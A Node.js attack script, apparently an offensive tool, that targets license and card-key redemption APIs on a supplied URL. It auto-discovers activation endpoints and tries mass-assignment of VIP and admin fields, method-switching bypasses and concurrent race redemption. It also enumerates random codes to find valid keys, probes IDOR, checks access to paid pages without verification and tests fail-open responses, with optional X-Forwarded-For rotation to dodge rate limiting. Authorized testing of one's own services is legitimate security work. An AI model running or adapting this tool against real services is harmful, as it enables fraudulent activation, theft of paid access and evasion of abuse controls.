#!/usr/bin/env node
import { installWebAuth } from "./_web_auth.mjs";
installWebAuth();
// cardkey_scan.mjs — 服务端卡密接口专项测试：参数篡改/批量赋值、方法&内容类型切换、竞态重放、卡密枚举、IDOR
// 用法: node tools/attacks/cardkey_scan.mjs <url> [--card TEST-0000-0000-0000] [--field card] [--concurrency 20] [--enum-count 50] [--json]
const UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36";
const args = process.argv.slice(2);
let url = args.find((a) => !a.startsWith("--"));
const jsonMode = args.includes("--json");
const opt = (n, d) => { const i = args.indexOf(n); return i >= 0 ? (args[i + 1] || d) : d; };
if (!url) { console.error("用法: node tools/attacks/cardkey_scan.mjs <url> [--card XXXX-XXXX-XXXX-XXXX] [--field card] [--concurrency 20] [--enum-count 50] [--idor-field userId] [--json]"); process.exit(2); }
const CARD = opt("--card", "TEST-0000-0000-0000");
const FIELD_RAW = opt("--field", "");
const CONC = Math.max(2, Number(opt("--concurrency", "20")) || 20);
const ENUM_N = Math.max(0, Number(opt("--enum-count", "50")) || 50);
const PATTERN = opt("--pattern", "XXXX-XXXX-XXXX-XXXX");
const CHARSET = opt("--charset", "digits");
const IDOR_FIELD = opt("--idor-field", "");
const AFTER_URL = opt("--after-url", "");
const DISCOVER = args.includes("--discover");
const DELAY_MS = Math.max(0, Number(opt("--delay-ms", "0")) || 0);
const XFF_ROTATE = args.includes("--xff-rotate");
let DISCOVERED = null;

function isSuccess(status, text) {
  if (status < 200 || status >= 300) return false;
  let j = null; try { j = JSON.parse(text); } catch {}
  if (j && typeof j === "object") {
    const v = j.data && typeof j.data === "object" ? j.data : j;
    if (v.success === true || v.ok === true || v.valid === true || v.vip === true || v.isVip === true || v.is_vip === true || v.role === "admin" || v.status === 1 || v.code === 0 || v.code === "0" || v.code === "OK" || v.code === "SUCCESS") return true;
    if (j.valid === true) return true;
    if (typeof v.expireAt === "number" && v.expireAt > 0 && v.vip) return true;
    // success:false 明确失败优先
    if (j.success === false || (j.code !== undefined && j.code !== 0 && j.code !== "0" && j.code !== "200" && j.code !== 200)) return false;
  }
  return /("success"\s*:\s*true|"valid"\s*:\s*true|"vip"\s*:\s*true|激活成功|验证成功|已激活|授权成功)/i.test(text);
}
function randIp() { return "10." + Math.floor(Math.random() * 250) + "." + Math.floor(Math.random() * 250) + "." + Math.floor(Math.random() * 250); }
async function req(urlStr, init = {}) {
  const ctl = new AbortController();
  const timer = setTimeout(() => ctl.abort(), 12000);
  try {
    const hdr = { "user-agent": UA, ...(init.headers || {}) };
    if (XFF_ROTATE) hdr["x-forwarded-for"] = randIp();
    const res = await fetch(urlStr, { ...init, headers: hdr, signal: ctl.signal });
    const text = await res.text();
    return { status: res.status, text, success: isSuccess(res.status, text), snippet: text.replace(/\s+/g, " ").slice(0, 140) };
  } catch (e) { return { status: 0, text: "", success: false, snippet: String(e.message || e) }; }
  finally { clearTimeout(timer); }
}
let FIELD_EFF = FIELD_RAW;
let DISCOVER_NOTE = "";
if (DISCOVER) {
  try {
    const page = await fetch(url, { headers: { "user-agent": UA }, signal: AbortSignal.timeout(12000) });
    const html = await page.text();
    const origin = new URL(url).origin;
    const scripts = [];
    const sr = /<script\b[^>]*\bsrc\s*=\s*["']?([^"'\s>]+)/gi; let m;
    while ((m = sr.exec(html))) { try { scripts.push(new URL(m[1], url).toString()); } catch {} }
    let blob = html;
    for (const su of scripts.slice(0, 6)) { try { const r = await fetch(su, { headers: { "user-agent": UA }, signal: AbortSignal.timeout(12000) }); if (r.ok) blob += "\n" + await r.text(); } catch {} }
    const eps = [...new Set((blob.match(/\/(?:api\/)?[A-Za-z0-9_\-./]*(?:card|license|activate|activation|redeem|verify|vip|cdkey)[A-Za-z0-9_\-./?=&:]*/gi) || []))];
    const flds = [...new Set((blob.match(/\b(card|cardKey|cardNo|cardCode|license|licenseKey|serial|cdkey|redeemCode)\b\s*[:=]/gi) || []).map((x) => x.replace(/[\s:=]/g, "")))];
    DISCOVERED = { scripts: scripts.slice(0, 6), endpoints: eps.slice(0, 5), fields: flds };
    if (eps.length) { url = origin + eps[0]; if (!opt("--field", "")) FIELD_EFF = flds[0] || FIELD; }
    else DISCOVER_NOTE = "no card/license endpoint found in page/JS";
  } catch (e) { DISCOVER_NOTE = "discover failed: " + String(e.message || e); }
}
const FIELD = FIELD_EFF || FIELD_RAW || "card";
const baseBody = { [FIELD]: CARD };
const baseline = await req(url, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify(baseBody) });
const findings = [];
const out = { url, card: CARD, field: FIELD, baseline, tamper: [], methods: [], race: null, enum: null, idor: null, findings }; if (DISCOVERED) out.discovered = DISCOVERED; if (DISCOVER_NOTE) out.discoverNote = DISCOVER_NOTE;

// 1) 参数篡改 / 批量赋值
const extras = [{ isVip: true }, { vip: true }, { role: "admin" }, { level: 999 }, { expireAt: 9999999999999 }, { status: 1 }, { count: 1 }, { limit: 999 }, { cardType: "forever" }];
for (const ex of extras) {
  const r = await req(url, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ ...baseBody, ...ex }) });
  out.tamper.push({ extra: ex, status: r.status, success: r.success, snippet: r.snippet });
  if (r.success && !baseline.success) findings.push({ type: "mass-assignment", extra: ex, status: r.status, snippet: r.snippet });
}
// 2) 方法 / 内容类型切换
const methodTries = [
  ["GET-query", () => req(url + (url.includes("?") ? "&" : "?") + encodeURIComponent(FIELD) + "=" + encodeURIComponent(CARD), { method: "GET" })],
  ["PUT-json", () => req(url, { method: "PUT", headers: { "content-type": "application/json" }, body: JSON.stringify(baseBody) })],
  ["PATCH-json", () => req(url, { method: "PATCH", headers: { "content-type": "application/json" }, body: JSON.stringify(baseBody) })],
  ["POST-form", () => req(url, { method: "POST", headers: { "content-type": "application/x-www-form-urlencoded" }, body: FIELD + "=" + encodeURIComponent(CARD) })],
  ["POST-text", () => req(url, { method: "POST", headers: { "content-type": "text/plain" }, body: JSON.stringify(baseBody) })],
];
for (const [name, fn] of methodTries) {
  const r = await fn();
  out.methods.push({ name, status: r.status, success: r.success, snippet: r.snippet });
  if (r.success && !baseline.success) findings.push({ type: "method-bypass", method: name, status: r.status, snippet: r.snippet });
}
// 3) 竞态：同一卡密并发 N 次
const raceRes = await Promise.all(Array.from({ length: CONC }, () => req(url, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify(baseBody) })));
const okCount = raceRes.filter((r) => r.success).length;
out.race = { sent: CONC, success: okCount, statuses: raceRes.slice(0, 5).map((r) => r.status) };
if (okCount >= 2) findings.push({ type: "race-redeem", sent: CONC, successCount: okCount, detail: "same card accepted " + okCount + " times concurrently" });
else if (okCount === 1) findings.push({ type: "single-success", sent: CONC, successCount: 1, detail: "card accepted once" });
// 4) 卡密枚举（格式字典）
if (ENUM_N > 0) {
  const pool = CHARSET === "alnum" ? "ABCDEFGHJKLMNPQRSTUVWXYZ23456789" : "0123456789";
  const gen = () => PATTERN.replace(/X/g, () => pool[Math.floor(Math.random() * pool.length)]);
  const rows = []; const sigs = {};
  for (let i = 0; i < ENUM_N; i += 1) {
    const cand = gen();
    if (i > 0 && DELAY_MS > 0) await new Promise((r) => setTimeout(r, DELAY_MS));
    const r = await req(url, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ [FIELD]: cand }) });
    const sig = r.status + "|" + r.text.length + "|" + (r.success ? "s" : "f");
    sigs[sig] = (sigs[sig] || 0) + 1;
    rows.push({ card: cand, status: r.status, success: r.success, len: r.text.length, snippet: r.snippet, sig });
    if (r.success) findings.push({ type: "valid-card", card: cand, status: r.status, snippet: r.snippet });
  }
  const mostCommon = Object.entries(sigs).sort((a, b) => b[1] - a[1])[0] || ["", 0];
  const baseSig = baseline.status + "|" + baseline.text.length + "|" + (baseline.success ? "s" : "f");
  const anomalies = rows.filter((r) => r.sig !== baseSig || (r.success && !baseline.success)).slice(0, 20);
  out.enum = { tried: ENUM_N, pattern: PATTERN, charset: CHARSET, baselineSig: baseSig, signatures: sigs, anomalies };
  if (anomalies.length) findings.push({ type: "card-enum-diff", anomalies: anomalies.length, detail: "responses differ from baseline signature " + baseSig, sample: anomalies[0] && anomalies[0].card });
}
// 5) IDOR（可选：改 body 中的用户/订单字段）
if (IDOR_FIELD) {
  out.idor = [];
  for (const v of [1, 2, 3, 0, -1]) {
    const r = await req(url, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ ...baseBody, [IDOR_FIELD]: v }) });
    out.idor.push({ value: v, status: r.status, success: r.success, snippet: r.snippet });
    if (r.success && !baseline.success) findings.push({ type: "idor", field: IDOR_FIELD, value: v, status: r.status, snippet: r.snippet });
  }
}
// 6) 跳过验证直接访问付费/功能接口
if (AFTER_URL) {
  const r = await req(AFTER_URL, { method: "GET" });
  const looksPaid = r.status >= 200 && r.status < 300 && /(vip|premium|admin|license|会员|已激活|dashboard|付费)/i.test(r.text);
  out.after = { url: AFTER_URL, status: r.status, success: looksPaid, snippet: r.snippet };
  if (looksPaid) findings.push({ type: "skip-verify", url: AFTER_URL, status: r.status, snippet: r.snippet });
}
// 7) fail-open：畸形/空请求是否被放行
out.failOpen = [];
for (const [cname, cbody] of [["malformed-json", "{bad"], ["empty-body", ""], ["missing-field", "{}"]]) {
  const r = await req(url, { method: "POST", headers: { "content-type": "application/json" }, body: cbody });
  out.failOpen.push({ case: cname, status: r.status, success: r.success, snippet: r.snippet });
  if (r.success && !baseline.success) findings.push({ type: "fail-open", case: cname, status: r.status, snippet: r.snippet });
}
if (out.enum) {
  const allStatuses = out.enum.anomalies.map((x) => x.status);
  out.rateLimit = { hit429: allStatuses.filter((x) => x === 429).length, hit403: allStatuses.filter((x) => x === 403).length };
}
out.verdict = findings.length ? "cardkey-vuln-found" : "no-finding";
if (jsonMode) console.log(JSON.stringify(out, null, 2));
else {
  console.log(`CARDKEY-SCAN ${url} field=${FIELD} baseline=${baseline.status}/${baseline.success} findings=${findings.length}`);
  console.log(`  tamper: ${out.tamper.filter((t) => t.success).map((t) => JSON.stringify(t.extra)).join(",") || "none"}`);
  console.log(`  methods: ${out.methods.filter((m) => m.success).map((m) => m.name).join(",") || "none"}`);
  console.log(`  race: ${okCount}/${CONC}  enum: ${out.enum ? out.enum.tried : 0} tried  idor: ${out.idor ? out.idor.length : 0}`);
  for (const f of findings.slice(0, 12)) console.log(`  [HIT] ${f.type} ${JSON.stringify(f).slice(0, 160)}`);
}
